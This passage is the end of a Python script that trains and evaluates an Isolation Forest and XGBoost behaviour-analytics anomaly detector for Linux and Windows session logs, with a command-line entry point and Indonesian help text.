            "xgboost": calc_binary_metrics(y_test[mask_zd], s_xgb_test[mask_zd], 50.0),
            "hybrid_ensemble": calc_binary_metrics(y_test[mask_zd], s_ens_test[mask_zd], 78.5),
        },
        "feature_importance_top10": importances[:10],
        "latency_benchmark": lat_bench,
        "artifacts": {
            "if_model": if_fname,
            "xgb_model": xgb_fname,
            "frozen_params": frozen_fname,
            "evaluation_metrics": eval_fname,
        },
    }
    (out_dir / eval_fname).write_text(json.dumps(eval_out, indent=2), encoding="utf-8")
    return eval_out


def main() -> int:
    parser = argparse.ArgumentParser(description="Training Dual-Pipeline 18F UEBA Sentinel v3.0")
    parser.add_argument("--os", choices=["linux", "windows", "both"], default="linux")
    parser.add_argument("--linux-csv", type=Path, default=DEFAULT_LINUX_CSV)
    parser.add_argument("--windows-csv", type=Path, default=DEFAULT_WINDOWS_CSV)
    parser.add_argument("--out-root", type=Path, default=DEFAULT_OUT_ROOT)
    parser.add_argument("--normal-train-frac", type=float, default=0.70)
    parser.add_argument("--if-only", action="store_true", help="Latih & kalibrasi IF + MAD saja tanpa XGBoost.")
    parser.add_argument(
        "--dry-run-synthetic-attacks",
        action="store_true",
        help="Gunakan sampel serangan sintetis in-memory jika attack_sessions Hari ke-14 belum ada.",
    )
    args = parser.parse_args()

    targets: List[Tuple[str, Path]] = []
    if args.os in {"linux", "both"}:
        targets.append(("linux", args.linux_csv))
    if args.os in {"windows", "both"}:
        targets.append(("windows", args.windows_csv))

    for os_key, csv_p in targets:
        if not csv_p.exists():
            print(f"[SKIP] CSV {os_key} tidak ditemukan: {csv_p}")
            continue
        print(f"\n=== MELATIH PIPELINE 18F: {os_key.upper()} ({csv_p.name}) ===")
        res = train_pipeline_for_os(
            os_type=os_key,
            csv_path=csv_p,
            out_root=args.out_root,
            normal_train_frac=args.normal_train_frac,
            if_only=args.if_only,
            dry_run_synthetic_attacks=args.dry_run_synthetic_attacks,
        )
        print(json.dumps(res, indent=2, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
